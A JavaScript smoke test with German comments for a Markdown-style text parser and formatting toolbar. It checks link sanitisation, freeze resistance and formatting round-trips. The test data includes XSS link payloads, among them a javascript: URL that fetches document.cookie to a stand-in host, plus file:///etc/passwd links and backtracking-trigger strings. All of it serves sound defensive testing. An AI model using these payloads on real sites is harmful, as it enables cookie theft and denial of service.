// Smoke-Test für den Text-Zerleger (src/app/lib/text-format.ts, 0 App Module.md 0.1.28).
//
// Abgesichert:
//   • Link-Prüfung: Allowlist, getarnte Schemata, protokoll-relative Ziele.
//     React setzt ein href ungeprüft ins DOM — diese Prüfung ist der EINZIGE
//     Schutz. Fällt sie, ist ein Schadcode-Link klickbar.
//   • Kein Einfrieren: bösartige Eingaben, an denen ein rückverfolgendes
//     Suchmuster hängen bliebe (gemessen: 58 Zeichen = 2,3 s bei /^\|(.+\|)+$/).
//   • Die 12 Bausteine und ihre Kanten.
//   • Rundlauf mit der Formatier-Leiste: was `applyFormat` schreibt, muss der
//     Zerleger auch lesen.
//   • Auswahl nach der Leiste: der frische Marker darf nicht unter Auswahl
//     stehen — sonst löscht ihn das nächste getippte Zeichen und der Knopf
//     bleibt folgenlos.
//
// Läuft als:  npx tsx tests/text-format.smoke.mjs

import { parseText, plainText, safeHref } from "../src/app/lib/text-format.ts";
import { applyFormat, boxAt, setBoxTone } from "../src/app/lib/diary-format.ts";

let pass = 0;
let fail = 0;
const ok = (cond, name) => {
  if (cond) {
    pass++;
  } else {
    fail++;
    console.error(`  FAIL: ${name}`);
  }
};

const first = (src) => parseText(src)[0];
/** Reiner Text eines Kastens. */
const inlineTextOf = (box) => box.paragraphs.map((p) => p.map((n) => n.value ?? "").join("")).join(" ");
/** Sammelt alle Inline-Knoten-Arten eines Absatzes, verschachtelt als "a>b". */
const shape = (nodes) =>
  nodes
    .map((n) => (n.children ? `${n.kind}>${shape(n.children)}` : n.kind))
    .join(",");
/** Findet den ersten Link irgendwo im Baum. */
function findLink(nodes) {
  for (const n of nodes ?? []) {
    if (n.kind === "link") return n;
    const deep = findLink(n.children);
    if (deep) return deep;
  }
  return null;
}

// ===== 1. Link-Prüfung: was DARF klickbar sein =====

ok(safeHref("https://aregoland.eu") === "https://aregoland.eu", "https ist erlaubt");
ok(safeHref("http://beispiel.de/pfad") === "http://beispiel.de/pfad", "http ist erlaubt");
ok(safeHref("mailto:hallo@aregoland.eu") === "mailto:hallo@aregoland.eu", "mailto ist erlaubt");
ok(safeHref("HTTPS://Aregoland.eu") === "HTTPS://Aregoland.eu", "Schema-Prüfung ist unabhängig von Groß/Klein");

// ===== 2. Link-Prüfung: was NICHT durchkommt =====

ok(safeHref("javascript:alert(1)") === null, "javascript: wird abgelehnt");
ok(safeHref("JaVaScRiPt:alert(1)") === null, "javascript: getarnt durch Groß/Klein wird abgelehnt");
ok(safeHref("vbscript:msgbox(1)") === null, "vbscript: wird abgelehnt");
ok(safeHref("data:text/html;base64,PHNjcmlwdD4=") === null, "data: wird abgelehnt");
ok(safeHref("file:///etc/passwd") === null, "file: wird abgelehnt");

// Das Schema muss am ANFANG stehen. Ohne diese Verankerung würde ein
// Schadcode-Ziel durchkommen, das irgendwo in sich eine erlaubte Adresse trägt.
ok(
  safeHref('javascript:fetch("https://boese.de/"+document.cookie)') === null,
  "Schadcode-Ziel wird abgelehnt, auch wenn es eine erlaubte Adresse in sich trägt",
);
ok(safeHref("javascript:x=mailto:a@b.de") === null, "Schadcode-Ziel mit erlaubtem Schema im Rumpf wird abgelehnt");
ok(safeHref("nicht-https://gut.de") === null, "erlaubtes Schema muss am Anfang stehen, nicht irgendwo");

// Die Tarnungen, an denen eine Sperrliste scheitert: Browser werfen diese
// Zeichen aus der URL, BEVOR sie das Schema lesen.
ok(safeHref("java\tscript:alert(1)") === null, "javascript: getarnt mit Tabulator wird abgelehnt");
ok(safeHref("java\nscript:alert(1)") === null, "javascript: getarnt mit Zeilenumbruch wird abgelehnt");
ok(safeHref("java\rscript:alert(1)") === null, "javascript: getarnt mit Wagenrücklauf wird abgelehnt");
ok(safeHref("  javascript:alert(1)") === null, "javascript: mit führenden Leerzeichen wird abgelehnt");
ok(safeHref("\\u0001javascript:alert(1)") === null, "javascript: mit führendem Steuerzeichen wird abgelehnt");
ok(safeHref("\\u0000javascript:alert(1)") === null, "javascript: mit führendem Null-Byte wird abgelehnt");

// Das Loch, das die alte Bibliothek offen ließ.
ok(safeHref("//fremde-seite.de/pwn") === null, "protokoll-relatives Ziel wird abgelehnt");
ok(safeHref("/hilfe") === null, "relativer Pfad wird nicht klickbar");
ok(safeHref("") === null, "leeres Ziel wird abgelehnt");
ok(safeHref("   ") === null, "Ziel aus reinem Leerraum wird abgelehnt");

// Geprüft und ausgeliefert muss dieselbe Zeichenkette sein — sonst läse der
// Browser aus dem href etwas anderes, als wir geprüft haben.
ok(safeHref("https://gut.de\t") === "https://gut.de", "ausgeliefert wird die geputzte Adresse, nicht die rohe");
ok(safeHref("\nhttps://gut.de") === "https://gut.de", "führender Umbruch wird abgeräumt, der Link bleibt gültig");

// ===== 3. Link-Prüfung im Text =====

{
  const p = first("Hier [klick mich](javascript:alert(1)) lang.");
  ok(findLink(p.children) === null, "Schadcode-Link im Text wird kein Link");
  ok(
    plainText("Hier [klick mich](javascript:alert(1)) lang.").includes("[klick mich](javascript:alert(1))"),
    "abgelehnter Link bleibt sichtbar stehen statt still zu verschwinden",
  );

  const good = first("Mehr auf [unserer Seite](https://aregoland.eu).");
  const link = findLink(good.children);
  ok(link && link.href === "https://aregoland.eu", "echte Web-Adresse wird ein Link");
  ok(link && link.children[0].value === "unserer Seite", "Link trägt seinen Text");
}

// ===== 4. Kein Einfrieren =====
//
// Jede dieser Eingaben legt ein rückverfolgendes Suchmuster lahm. Grenze 200 ms
// mit viel Luft: gemessen liegt jeder Fall unter 5 ms, das alte Muster brauchte
// bei Fall 1 rund 2300 ms.

/** Muss zu MAX_INPUT in text-format.ts passen — der schlimmste erlaubte Fall. */
const MAX = 200_000;

// 1530o: up to five samples, the first one under the limit passes. Noise only
// ever adds time, so the best sample is the closest reading of the parser; a
// single sample under gate load read 609-1546 ms for an honest parser (red 31 of
// 36 at 12 in parallel), best-of-five stayed <= 336 ms. The limit itself is kept:
// it is the only check that catches a raised MAX_LINK (5000 -> ~3 s, every
// sample over), which the linearity check below cannot see.
const schnell = (name, src, grenze = 200) => {
  let ms = Infinity;
  for (let n = 0; n < 5 && ms >= grenze; n++) {
    const t0 = process.hrtime.bigint();
    parseText(src);
    ms = Math.min(ms, Number(process.hrtime.bigint() - t0) / 1e6);
  }
  ok(ms < grenze, `${name} (${ms.toFixed(1)} ms, Grenze ${grenze} ms)`);
};

schnell("bösartige Tabellenzeile friert nicht ein", "|" + "a|".repeat(28) + "x");
schnell("bösartige Tabellenzeile, doppelt so lang, friert nicht ein", "|" + "a|".repeat(56) + "x");
schnell("Sternchen-Kette friert nicht ein", "*".repeat(64) + "X");
schnell("Unterstrich-Kette friert nicht ein", "_".repeat(64) + "X");
schnell("offene Code-Zeichen frieren nicht ein", "`".repeat(64) + "X");
schnell("Klammer-Kette friert nicht ein", "[".repeat(64) + "x");
schnell("tiefe Verschachtelung friert nicht ein", "> ".repeat(400) + "tief");
schnell("langer Fließtext bleibt flott", "Wort ".repeat(20000), 400);

// Die Sucher sind handgeschrieben, nicht regex-basiert — genau die waren die
// quadratische Falle: ohne Deckel sucht JEDES `[` bis zum Textende und das
// nächste fängt von vorn an (gemessen 7 s bei 100 000, 33 s am Limit).
schnell("Klammer-Kette am Limit friert nicht ein", "[".repeat(MAX), 600);
schnell("Klammer-Paare am Limit frieren nicht ein", "[](".repeat(Math.floor(MAX / 3)), 600);
schnell("Unterstrich-Kette am Limit friert nicht ein", " _a".repeat(Math.floor(MAX / 3)), 600);
schnell("Sternchen-Kette am Limit friert nicht ein", " *a".repeat(Math.floor(MAX / 3)), 600);
schnell("Text am Limit ohne Leerzeilen friert nicht ein", "Zeile\n".repeat(Math.floor(MAX / 6)), 600);
schnell("harte Umbrüche am Limit frieren nicht ein", "a  \n".repeat(Math.floor(MAX / 4)), 600);

// Die Zerlegung muss linear bleiben, nicht nur „schnell genug": vervierfacht
// sich die Zeit beim Verdoppeln, ist die quadratische Falle zurück.
{
  const dauer = (n) => {
    const src = "[".repeat(n);
    const t0 = process.hrtime.bigint();
    parseText(src);
    return Number(process.hrtime.bigint() - t0) / 1e6;
  };
  // The fastest of several samples, not a single one: a single sample on a
  // loaded machine (the build server, beside a running gate) caught a GC pause
  // or a descheduled slice and read 36x — red 2 of 3 runs at 1322a, green here.
  // Noise only ever adds time, so the minimum is the closest reading of the
  // parser itself; a quadratic parser stays ~16x on minimums too.
  // 1530m: the small sample at 25k took under 1 ms, where noise is a large share
  // of the reading — under gate load (6 at a time) it read 9.9x and went red for a
  // linear parser (reproduced: 9.7x and 9.8x at 12 in parallel). 50k -> 200k (the
  // input cap, MAX_INPUT) keeps the same 4x step with ~1.5 ms vs ~10 ms samples:
  // 4.1x-7.4x at 12 in parallel. A quadratic parser stays ~16x at any size.
  //
  // 2587: the two sizes are sampled interleaved, not as two blocks one after the
  // other — a load burst over the ~70 ms block of large samples read 25.6x in the
  // bolt (6 at a time) and 13.1x once in 36 at 12 in parallel, for an unchanged
  // parser. Interleaved, a burst lands on both sides alike. Over the limit, it
  // samples again (up to three rounds, the minima kept): noise only adds time, a
  // quadratic parser stays ~16x in every round.
  dauer(20000); // aufwärmen
  let klein = Infinity;
  let gross = Infinity;
  for (let runde = 0; runde < 3 && !(gross / Math.max(klein, 0.5) < 9); runde++) {
    for (let i = 0; i < 7; i++) {
      klein = Math.min(klein, dauer(50000));
      gross = Math.min(gross, dauer(200000));
    }
  }
  klein = Math.max(klein, 0.5);
  // Bei linearem Verhalten wäre der Faktor ~4; quadratisch wären es ~16.
  ok(gross / klein < 9, `Zerlegung bleibt linear (4x Eingabe -> ${(gross / klein).toFixed(1)}x Zeit, nicht ~16x)`);
}

// ===== 5. Betonung =====

ok(shape(first("**fett**").children) === "bold>text", "fett");
ok(shape(first("*kursiv*").children) === "italic>text", "kursiv mit Sternchen");
ok(shape(first("***beides***").children) === "bold>italic>text", "fett und kursiv zusammen");
ok(shape(first("**fett *und kursiv* fett**").children) === "bold>text,italic>text,text", "kursiv innerhalb von fett");

// `_` ist Kursiv nur an Wortgrenzen — sonst zerfiele jeder Bezeichner.
ok(shape(first("_Stand: 16.06.2026_").children) === "italic>text", "kursiv mit Unterstrich (so steht es in der Bedienungs-Doku)");
ok(plainText("snake_case_name") === "snake_case_name", "Unterstrich im Wort bleibt Text");
ok(shape(first("snake_case_name").children) === "text", "snake_case erzeugt kein Kursiv");
// Dieser Fall hängt allein an der Öffne-Regel: der zweite Unterstrich steht am
// Wortende und dürfte schließen — der erste darf darum gar nicht erst öffnen.
ok(plainText("a_b c_ d") === "a_b c_ d", "Unterstrich im Wort öffnet auch dann nicht, wenn später einer schließen könnte");
ok(shape(first("a_b c_ d").children) === "text", "Unterstrich im Wort erzeugt kein Kursiv über Wortgrenzen hinweg");
// Und dieser allein an der Schließ-Regel: der Unterstrich mitten im Wort darf
// das Kursiv nicht vorzeitig beenden, sonst zerreißt der Satz.
ok(plainText("_snake_case ist wichtig_") === "snake_case ist wichtig", "kursiver Satz darf selbst einen Unterstrich enthalten");
ok(shape(first("_snake_case ist wichtig_").children) === "italic>text", "kursiv reicht über den Unterstrich im Wort hinweg");

// Ein Betonungs-Zeichen mit Leerraum dahinter öffnet nicht, eines mit Leerraum
// davor schließt nicht. Ohne diese Regel verschwänden die Sternchen aus einer
// Einkaufsliste — und „nie stillschweigend geschluckt" wäre gebrochen.
ok(plainText("Butter * Milch * Eier") === "Butter * Milch * Eier", "Sternchen als Trenner bleiben stehen (Einkaufsliste)");
ok(shape(first("Butter * Milch * Eier").children) === "text", "freistehende Sternchen erzeugen kein Kursiv");
ok(plainText("2 * 3 * 4") === "2 * 3 * 4", "Mal-Zeichen bleiben stehen");
ok(plainText("5 ** 2 ** 3") === "5 ** 2 ** 3", "doppelte Sternchen als Trenner bleiben stehen");
ok(plainText("Fußnote *") === "Fußnote *", "einzelnes Sternchen am Ende bleibt");
ok(shape(first("*kursiv*").children) === "italic>text", "Kursiv ohne Leerraum funktioniert weiterhin");

// Unpaarige und maskierte Zeichen
ok(plainText("2 * 3 = 6") === "2 * 3 = 6", "einzelnes Sternchen bleibt Text");
ok(plainText("**offen ohne Ende") === "**offen ohne Ende", "unpaariges fett bleibt Text");
ok(plainText("\\*kein Kursiv\\*") === "*kein Kursiv*", "maskiertes Sternchen bleibt Zeichen");

// ===== 6. Code =====

{
  const p = first("Nimm `const x = 1` her.");
  ok(shape(p.children) === "text,code,text", "Code im Satz");
  ok(p.children[1].value === "const x = 1", "Code-Inhalt stimmt");

  const inner = first("`*kein Kursiv*`");
  ok(inner.children[0].kind === "code", "Code gewinnt vor Betonung");
  ok(inner.children[0].value === "*kein Kursiv*", "Sternchen in Code bleiben stehen");

  const tick = first("``ein ` Zeichen``");
  ok(tick.children[0].kind === "code" && tick.children[0].value === "ein ` Zeichen", "Code kann das eigene Zeichen tragen");

  const block = first("```\nZeile 1\nZeile 2\n```");
  ok(block.kind === "codeBlock" && block.value === "Zeile 1\nZeile 2", "Code-Block über mehrere Zeilen");
  ok(first("```\n**kein fett**\n```").value === "**kein fett**", "im Code-Block wird nichts formatiert");
}

// ===== 7. Überschriften =====

ok(first("# Titel").kind === "heading" && first("# Titel").level === 1, "Überschrift Ebene 1");
ok(first("## Titel").level === 2, "Überschrift Ebene 2");
ok(first("### Titel").level === 3, "Überschrift Ebene 3");
ok(first("#### Titel").kind === "paragraph", "vierte Ebene gibt es nicht — bleibt Absatz");
ok(first("#kein Titel").kind === "paragraph", "Raute ohne Leerzeichen ist keine Überschrift");
ok(shape(first("## **Fetter** Titel").children) === "bold>text,text", "Überschrift trägt Betonung");

// ===== 8. Trennlinie vor Liste =====

ok(first("---").kind === "rule", "Trennlinie mit Strichen");
ok(first("***").kind === "rule", "Trennlinie mit Sternchen");
ok(first("* * *").kind === "rule", "Sternchen mit Leerzeichen ist eine Trennlinie, KEINE Aufzählung");
ok(first("- - -").kind === "rule", "Striche mit Leerzeichen sind eine Trennlinie");
ok(first("--").kind === "paragraph", "zwei Striche sind keine Trennlinie");

// ===== 9. Listen =====

{
  const ul = first("- eins\n- zwei");
  ok(ul.kind === "list" && !ul.ordered && ul.items.length === 2, "Aufzählung mit zwei Punkten");

  const ol = first("1. eins\n2. zwei");
  ok(ol.kind === "list" && ol.ordered && ol.items.length === 2, "nummerierte Liste");
  ok(first("3. drei\n4. vier").start === 3, "nummerierte Liste merkt sich den Anfang");

  const nested = first("- oben\n  - drunter\n- wieder oben");
  ok(nested.items.length === 2, "verschachtelte Liste: zwei Punkte auf oberster Ebene");
  ok(nested.items[0].sub.length === 1 && nested.items[0].sub[0].kind === "list", "verschachtelte Liste hängt am ersten Punkt");

  ok(shape(first("- **fett** im Punkt").items[0].children) === "bold>text,text", "Listenpunkt trägt Betonung");
}

// ===== 10. Zitat =====

{
  const q = first("> zitiert");
  ok(q.kind === "quote" && q.blocks[0].kind === "paragraph", "Zitat");
  ok(plainText("> zitiert") === "zitiert", "Zitat-Zeichen fällt in der Vorschau weg");
}

// ===== 11. Tabelle =====

{
  const t = first("| a | b |\n| --- | --- |\n| 1 | 2 |");
  ok(t.kind === "table", "Tabelle erkannt");
  ok(t.head.length === 2, "Tabelle: zwei Kopfzellen");
  ok(t.rows.length === 1 && t.rows[0].length === 2, "Tabelle: eine Zeile mit zwei Zellen");

  const align = first("| a | b | c |\n| :-- | :-: | --: |\n| 1 | 2 | 3 |");
  ok(align.align.join(",") === "left,center,right", "Tabelle: Ausrichtung je Spalte");

  const ragged = first("| a | b |\n| --- | --- |\n| 1 |");
  ok(ragged.rows[0].length === 2, "Tabelle: kurze Zeile wird auf Kopf-Breite aufgefüllt");

  // Eine längere Zeile darf ihre Zellen nicht verlieren — „nie geschluckt".
  const lang = first("| a |\n| --- |\n| 1 | 2 | 3 |");
  ok(lang.rows[0].length === 3, "Tabelle: längere Zeile behält alle Zellen");
  ok(lang.rows[0][2][0].value === "3", "Tabelle: Zelle jenseits der Kopf-Breite bleibt erhalten");

  const esc = first("| a | b |\n| --- | --- |\n| x \\| y | 2 |");
  ok(esc.rows[0][0][0].value === "x | y", "Tabelle: maskierter Strich bleibt in der Zelle");

  ok(first("| kein | kopf |").kind === "paragraph", "Tabelle ohne Trennzeile ist keine Tabelle");

  // Zell-Explosion: Zellen sind Spalten × Zeilen. Ohne Deckel machen 5 KB
  // Eingabe 820 000 Zellen und der Browser stirbt beim Anzeigen (gemessen).
  {
    const spalten = 400;
    const src = "|".repeat(spalten) + "\n|" + " --- |".repeat(spalten) + "\n" + "|x|\n".repeat(500);
    const t0 = process.hrtime.bigint();
    const blocks = parseText(src);
    const ms = Number(process.hrtime.bigint() - t0) / 1e6;
    const tabelle = blocks.find((b) => b.kind === "table");
    ok(!tabelle, "übermäßig breite Kopfzeile wird keine Tabelle, sondern bleibt Text");
    ok(ms < 200, `übermäßig breite Tabelle bleibt flott (${ms.toFixed(0)} ms)`);

    // Gegenprobe: eine normal breite Tabelle mit vielen Zeilen bleibt eine.
    const schmal = parseText("| a | b |\n| --- | --- |\n" + "| 1 | 2 |\n".repeat(2000));
    ok(schmal[0].kind === "table" && schmal[0].rows.length === 2000, "normal breite Tabelle mit vielen Zeilen bleibt eine Tabelle");
  }

  // Die Zellzahl muss mit der Eingabe wachsen, nicht als Produkt explodieren.
  {
    const zellen = (spalten, zeilen) => {
      const src = "|" + " h |".repeat(spalten) + "\n|" + " --- |".repeat(spalten) + "\n" + ("|" + " x |".repeat(spalten) + "\n").repeat(zeilen);
      const t = parseText(src).find((b) => b.kind === "table");
      return t ? t.head.length + t.rows.length * (t.rows[0]?.length ?? 0) : 0;
    };
    ok(zellen(20, 100) === 2020, "Tabelle im erlaubten Rahmen erzeugt genau so viele Zellen wie beschrieben");
    ok(zellen(30, 100) === 0, "Tabelle jenseits der Spalten-Grenze erzeugt gar keine Zellen");
  }
}

// ===== 12. Absätze und Umbrüche =====

ok(parseText("eins\n\nzwei").length === 2, "Leerzeile trennt zwei Absätze");
ok(shape(first("weich\numbrochen").children) === "text", "einfacher Umbruch bleibt ein Absatz");
ok(shape(first("hart  \numbrochen").children) === "text,break,text", "zwei Leerzeichen erzwingen einen Umbruch");
ok(parseText("").length === 0, "leerer Text ergibt nichts");
ok(parseText("   ").length === 0, "Text aus Leerraum ergibt nichts");

// ===== 13. Vorschau =====

ok(plainText("# Titel\n\n**fett** und `code`") === "Titel fett und code", "Vorschau zieht alle Zeichen ab");
ok(!plainText("| a | b |\n| --- | --- |\n| 1 | 2 |").includes("|"), "Vorschau zeigt keine Tabellen-Striche");
ok(!plainText("- Punkt").includes("-"), "Vorschau zeigt keine Aufzählungs-Striche");

// ===== 14. Rundlauf mit der Formatier-Leiste =====
//
// Was die Leiste (0.1.25) schreibt, muss der Zerleger lesen können — sonst
// drückt der Nutzer „Fett" und sieht Sternchen.

{
  const bold = applyFormat("Hallo Welt", 0, 5, "bold");
  ok(shape(first(bold.text).children) === "bold>text,text", "Leiste: Fett wird gelesen");

  const italic = applyFormat("Hallo Welt", 0, 5, "italic");
  ok(shape(first(italic.text).children) === "italic>text,text", "Leiste: Kursiv wird gelesen");

  const both = applyFormat(applyFormat("Hallo", 0, 5, "bold").text, 0, 9, "italic");
  ok(shape(first(both.text).children) === "bold>italic>text", "Leiste: Fett und dann Kursiv wird gelesen");

  ok(first(applyFormat("Hallo", 0, 5, "heading").text).kind === "heading", "Leiste: Überschrift wird gelesen");
  ok(first(applyFormat("Hallo", 0, 5, "list").text).kind === "list", "Leiste: Aufzählung wird gelesen");
  ok(first(applyFormat("Hallo", 0, 5, "orderedList").text).kind === "list", "Leiste: nummerierte Liste wird gelesen");
  ok(first(applyFormat("Hallo", 0, 5, "quote").text).kind === "quote", "Leiste: Zitat wird gelesen");

  const table = applyFormat("Hallo", 5, 5, "table");
  ok(parseText(table.text).some((b) => b.kind === "table"), "Leiste: Tabelle wird gelesen");
}

// ===== 15. Auswahl nach der Formatier-Leiste =====
//
// Die Auswahl, die `applyFormat` zurückgibt, setzt der Composer per
// `setSelectionRange` ins Schreibfeld. Steht der frische Marker mit unter
// Auswahl, löscht ihn das nächste getippte Zeichen — der Knopf wäre folgenlos
// (gemessen: „Überschrift" drücken, lostippen, „Titel" statt „## Titel").

/** Tippt ein Zeichen in die hinterlassene Auswahl — genau das macht das Schreibfeld. */
const tippen = (r, zeichen = "X") => `${r.text.slice(0, r.start)}${zeichen}${r.text.slice(r.end)}`;

{
  // Der Kern-Fall: leeres Feld, Knopf, lostippen. Der Marker muss stehen bleiben.
  for (const [tool, marker, art] of [
    ["heading", "## ", "heading"],
    ["list", "- ", "list"],
    ["orderedList", "1. ", "list"],
    ["quote", "> ", "quote"],
  ]) {
    const r = applyFormat("", 0, 0, tool);
    ok(r.text === marker, `Leiste im leeren Feld: ${tool} schreibt "${marker}"`);
    ok(r.start === marker.length && r.end === marker.length, `Leiste im leeren Feld: ${tool} lässt einen Cursor hinter dem Marker, keine Auswahl`);
    ok(tippen(r) === `${marker}X`, `Leiste im leeren Feld: ${tool} — der Marker überlebt das erste getippte Zeichen`);
    ok(first(tippen(r)).kind === art, `Leiste im leeren Feld: ${tool} — das Getippte wird als ${art} gelesen`);
  }

  // Fett/Kursiv/Tabelle waren nie betroffen — festnageln, damit sie es bleiben.
  const fett = applyFormat("", 0, 0, "bold");
  ok(fett.start === 2 && fett.end === 2, "Leiste im leeren Feld: Fett lässt den Cursor zwischen den Sternchen");
  ok(tippen(fett) === "**X**", "Leiste im leeren Feld: Fett — das Getippte landet zwischen den Sternchen");
  ok(shape(first(tippen(fett)).children) === "bold>text", "Leiste im leeren Feld: das Getippte wird fett gelesen");

  const kursiv = applyFormat("", 0, 0, "italic");
  ok(kursiv.start === 1 && kursiv.end === 1, "Leiste im leeren Feld: Kursiv lässt den Cursor zwischen den Sternchen");
  ok(shape(first(tippen(kursiv)).children) === "italic>text", "Leiste im leeren Feld: das Getippte wird kursiv gelesen");

  const tabelle = applyFormat("", 0, 0, "table");
  ok(tabelle.start === tabelle.end, "Leiste im leeren Feld: die Tabelle lässt einen Cursor, keine Auswahl");
  ok(tippen(tabelle).startsWith("| X |"), "Leiste im leeren Feld: der Cursor sitzt in der ersten Zelle");
}

{
  // Cursor mitten im Wort: der Marker kommt an den Zeilenanfang, der Cursor
  // rückt um ihn mit — er springt nicht weg.
  const mitte = applyFormat("Hallo", 2, 2, "list");
  ok(mitte.text === "- Hallo", "Leiste: Aufzählung setzt den Marker an den Zeilenanfang");
  ok(mitte.start === 4 && mitte.end === 4, "Leiste: der Cursor rückt um den Marker mit und bleibt im Wort");
  ok(tippen(mitte) === "- HaXllo", "Leiste: Tippen fügt an der alten Stelle ein, statt die Zeile zu ersetzen");

  // Cursor am Zeilenende: der Nutzer schreibt einfach weiter.
  const ende = applyFormat("Hallo", 5, 5, "heading");
  ok(ende.text === "## Hallo", "Leiste: Überschrift vor der Zeile, in der der Cursor steht");
  ok(ende.start === 8 && ende.end === 8, "Leiste: am Zeilenende bleibt der Cursor hinter dem Text");
  ok(tippen(ende) === "## HalloX", "Leiste: nach der Überschrift schreibt der Nutzer weiter");

  // Eine markierte Zeile: Cursor statt Auswahl, damit der Marker sicher ist.
  const eine = applyFormat("Hallo", 0, 5, "quote");
  ok(eine.text === "> Hallo", "Leiste: Zitat für eine markierte Zeile");
  ok(eine.start === eine.end, "Leiste: eine markierte Zeile hinterlässt einen Cursor, keine Auswahl");
  ok(tippen(eine) === "> HalloX", "Leiste: der Marker überlebt auch nach einer markierten Zeile");

  // Nur die eigene Zeile wird angefasst, nicht die Nachbarn.
  const nachbar = applyFormat("eins\nzwei", 6, 6, "heading");
  ok(nachbar.text === "eins\n## zwei", "Leiste: der Marker trifft nur die Zeile, in der der Cursor steht");
  ok(nachbar.start === 9 && nachbar.end === 9, "Leiste: der Cursor bleibt in der zweiten Zeile stehen");

  // Entwurf beginnt mit einer Leerzeile, Cursor ganz oben (Pos1). Stelle 0 liegt
  // immer auf der ersten Zeile — `lastIndexOf` klemmt eine negative Suchstelle
  // aber auf 0 und fand darum den Umbruch der eigenen Zeile: der Marker wurde
  // hinter dem Umbruch als neue Zeile eingeschoben („\n## \nabc", der Text wuchs
  // um einen Umbruch), stand ganz unter Auswahl und war nach dem ersten Zeichen
  // restlos weg („\nX\nabc").
  const oben = applyFormat("\nabc", 0, 0, "heading");
  ok(oben.text === "## \nabc", "Leiste: bei führender Leerzeile kommt der Marker auf die erste Zeile, nicht auf die zweite");
  // Nicht die blosse Zahl prüfen: im alten, kaputten Text läge Stelle 3 ebenfalls
  // im Marker. Vor dem Cursor muss GENAU der Marker stehen.
  ok(oben.text.slice(0, oben.start) === "## " && oben.start === oben.end, "Leiste: bei führender Leerzeile steht der Cursor hinter dem Marker, nicht darin");
  ok(tippen(oben) === "## X\nabc", "Leiste: bei führender Leerzeile überlebt der Marker das erste getippte Zeichen");
  const obenGetippt = parseText(tippen(oben));
  ok(obenGetippt.map((b) => b.kind).join(",") === "heading,paragraph", "Leiste: bei führender Leerzeile wird nur die erste Zeile Überschrift, der Text darunter bleibt Absatz");
}

{
  // Mehrere markierte Zeilen: die Auswahl bleibt auf dem Block stehen. Sie ist
  // hier sinnvoll — der Nutzer sieht, was er umformatiert hat, und kann direkt
  // den nächsten Knopf darauf drücken.
  const zwei = applyFormat("eins\nzwei", 0, 9, "list");
  ok(zwei.text === "- eins\n- zwei", "Leiste: Aufzählung setzt vor jede markierte Zeile einen Marker");
  ok(zwei.start === 0 && zwei.end === zwei.text.length, "Leiste: mehrere Zeilen bleiben unter Auswahl");

  const nummern = applyFormat("eins\nzwei", 0, 9, "orderedList");
  ok(nummern.text === "1. eins\n2. zwei", "Leiste: die nummerierte Liste zählt je Zeile hoch");
  ok(nummern.start === 0 && nummern.end === nummern.text.length, "Leiste: auch die nummerierte Liste hält die Auswahl über dem Block");

  // Genau dafür ist die Auswahl da: zweiter Knopf auf denselben Block.
  const zitiert = applyFormat(zwei.text, zwei.start, zwei.end, "quote");
  ok(zitiert.text === "> - eins\n> - zwei", "Leiste: der zweite Knopf trifft denselben Block noch einmal");
  ok(first(zitiert.text).kind === "quote", "Leiste: zitierte Aufzählung wird gelesen");
}

{
  // Umschalt+Pfeil-ab vom Zeilenanfang aus: sichtbar markiert ist EINE Zeile,
  // die Auswahl endet aber schon auf Spalte 0 der nächsten. Diese nur mit ihrem
  // Anfang berührte Zeile bekommt keinen Marker — markiert ist, was der Nutzer
  // markiert sieht.
  const abwaerts = applyFormat("eins\nzwei", 0, 5, "list");
  ok(abwaerts.text === "- eins\nzwei", "Leiste: eine Auswahl bis Spalte 0 der Folgezeile lässt diese Zeile aus");
  ok(abwaerts.start === abwaerts.end, "Leiste: bleibt so nur eine Zeile übrig, hinterlässt die Leiste einen Cursor");
  // Nicht die blosse Zahl prüfen: der Cursor muss am Ende der formatierten
  // Zeile stehen, nicht in der ausgelassenen darunter.
  ok(abwaerts.text.slice(0, abwaerts.start) === "- eins", "Leiste: der Cursor bleibt in der markierten Zeile, statt in die ausgelassene zu rutschen");
  ok(tippen(abwaerts) === "- einsX\nzwei", "Leiste: das erste getippte Zeichen landet in der markierten Zeile");
  ok(parseText(abwaerts.text).map((b) => b.kind).join(",") === "list,paragraph", "Leiste: nur die markierte Zeile wird Aufzählung, die darunter bleibt Absatz");

  // Die Regel greift nur bei echter Auswahl: der blosse Cursor auf Spalte 0
  // formatiert weiter die Zeile, in der er steht.
  const cursorSpalte0 = applyFormat("eins\nzwei", 5, 5, "list");
  ok(cursorSpalte0.text === "eins\n- zwei", "Leiste: der blosse Cursor auf Spalte 0 formatiert seine eigene Zeile");
  ok(cursorSpalte0.text.slice(0, cursorSpalte0.start) === "eins\n- " && cursorSpalte0.start === cursorSpalte0.end, "Leiste: auf Spalte 0 rückt der Cursor um den Marker mit");

  // Nur die angebrochene Zeile fällt weg — die voll markierten bleiben alle.
  const drei = applyFormat("eins\nzwei\ndrei", 0, 10, "list");
  ok(drei.text === "- eins\n- zwei\ndrei", "Leiste: von drei Zeilen bekommen die zwei markierten einen Marker, die angebrochene nicht");
  ok(drei.start === 0 && drei.end === 13, "Leiste: die Auswahl bleibt auf dem Block, der wirklich formatiert wurde");

  // Markiert ist nur der Umbruch selbst: das ist das Ende der ersten Zeile.
  const nurUmbruch = applyFormat("eins\nzwei", 4, 5, "list");
  ok(nurUmbruch.text === "- eins\nzwei", "Leiste: ist nur der Umbruch markiert, trifft der Marker die Zeile davor");

  // Die Regel sitzt in `prefixLines` — alle vier Zeilen-Werkzeuge gehen hindurch.
  ok(applyFormat("eins\nzwei", 0, 5, "heading").text === "## eins\nzwei", "Leiste: Überschrift lässt die angebrochene Folgezeile ebenfalls aus");
  ok(applyFormat("eins\nzwei", 0, 5, "quote").text === "> eins\nzwei", "Leiste: Zitat lässt die angebrochene Folgezeile ebenfalls aus");
  ok(applyFormat("eins\nzwei", 0, 5, "orderedList").text === "1. eins\nzwei", "Leiste: die nummerierte Liste lässt die angebrochene Folgezeile ebenfalls aus");
}

// ===== 16. Grenzen =====

{
  const riesig = "a".repeat(250_000);
  const t0 = process.hrtime.bigint();
  const blocks = parseText(riesig);
  const ms = Number(process.hrtime.bigint() - t0) / 1e6;
  ok(blocks.length === 1, "übergroßer Text wird abgeschnitten statt verweigert");
  // Die Grenze muss wirklich greifen, nicht nur „irgendwie durchlaufen".
  ok(plainText(riesig).length === 200_000, "übergroßer Text wird auf die Grenze gekürzt");
  ok(plainText("a".repeat(1000)).length === 1000, "normaler Text wird nicht gekürzt");
  ok(ms < 400, `übergroßer Text bleibt flott (${ms.toFixed(1)} ms)`);

  const tief = parseText("- a\n" + "  ".repeat(40) + "- tief");
  ok(Array.isArray(tief), "sehr tiefe Verschachtelung wirft nicht");
}

